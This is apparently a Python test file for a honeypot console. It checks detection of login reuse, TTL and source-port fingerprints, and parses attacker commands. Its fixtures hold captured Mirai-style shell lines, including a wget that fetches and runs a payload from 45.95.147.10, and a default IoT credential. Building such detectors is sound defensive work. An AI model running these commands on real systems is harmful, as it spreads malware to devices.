"""Looking for a login or reusing one, mixed TTLs, port blocks, and what dates a server."""

import json

from test_console_repeats import IP, console, one_hour, session

from flensburg.console.config import MemoryConfig
from flensburg.console.correlate import Correlator, server_notes
from flensburg.console.dissect import source_port_habit
from flensburg.console.memory import LongMemory


def test_reuse_of_a_login_that_worked(tmp_path, monkeypatch):
    one_hour(monkeypatch)
    hub = console(tmp_path)
    for i in range(1, 21):
        hub.publish("vps", session(i))
    phases = hub.correlator.profile(IP)["login_phases"]
    assert phases["phase"] == "reuse" and (phases["reused"], phases["sessions"]) == (19, 20)
    assert phases["login"] == ["root", "xc3511", 20]
    hub.store.flush()
    hub.store.close()
    again = console(tmp_path)
    again.restore()
    assert again.correlator.profile(IP)["login_phases"] == phases


def test_a_search_is_no_reuse(tmp_path):
    hub = console(tmp_path)
    for i in range(1, 11):
        hub.publish("vps", session(i, password=f"p{i}"))
    assert hub.correlator.profile(IP)["login_phases"] is None


def test_unusual_port_ranges():
    block = [28994 + (i * 577) % 1837 for i in range(40)]
    habit = source_port_habit(block, kernel=True)
    assert habit["habit"] == "unusual-range" and "each customer" in habit["text"]
    assert source_port_habit([1025 + (i * 577) % 3900 for i in range(40)],
                             kernel=True)["habit"] == "old-system"
    assert source_port_habit(block) is None  # hand-made SYNs may use any


def test_mixed_ttl_of_real_connections_only():
    corr = Correlator(10 ** 9)
    for i in range(40):
        crafted = i % 2
        corr.observe({"ip": IP, "t": 1e9 + i, "k": "syn", "a": "vps", "dp": 23, "sp": 1000 + i,
                      "d": {"ttl": 60 if crafted else 49 + (i // 2) % 2, "window": 14480,
                            "tcp_options": "" if crafted else "M1440,S,T,N,W5"}}, 1e9 + i)
    assert corr.profile(IP)["ttl_mix"] == [[49, 10], [50, 10]]


COMMANDS = ["enable", "/bin/busybox QNQRFT",
            "cd /tmp; wget http://45.95.147.10:7001/i; ./i; /bin/busybox echo -e 'DMSWXMGG'"]


def test_server_notes():
    assert server_notes(COMMANDS) == ({"45.95.147.10": {7001}}, ["QNQRFT", "DMSWXMGG"])
    assert server_notes(["wget http://45.95.147.10/i; /bin/busybox wget"])[0] == {
        "45.95.147.10": {80}}


def test_servers_keep_their_ports_and_markers(tmp_path):
    hub = console(tmp_path)
    hub.memory = LongMemory(MemoryConfig(), tmp_path)
    r = session(1)
    r["detail"] |= {"commands": COMMANDS, "text": "\n".join(COMMANDS)}
    hub.publish("vps", r)
    assert json.loads(hub.buffer[-1])["ix"]["hosts"] == ["45.95.147.10"]
    hub.memory.flush()
    hub.memory.close()
    (row,) = LongMemory(MemoryConfig(), tmp_path).servers([IP]).values()
    assert row["ports"] == [7001] and row["markers"] == ["QNQRFT", "DMSWXMGG"]
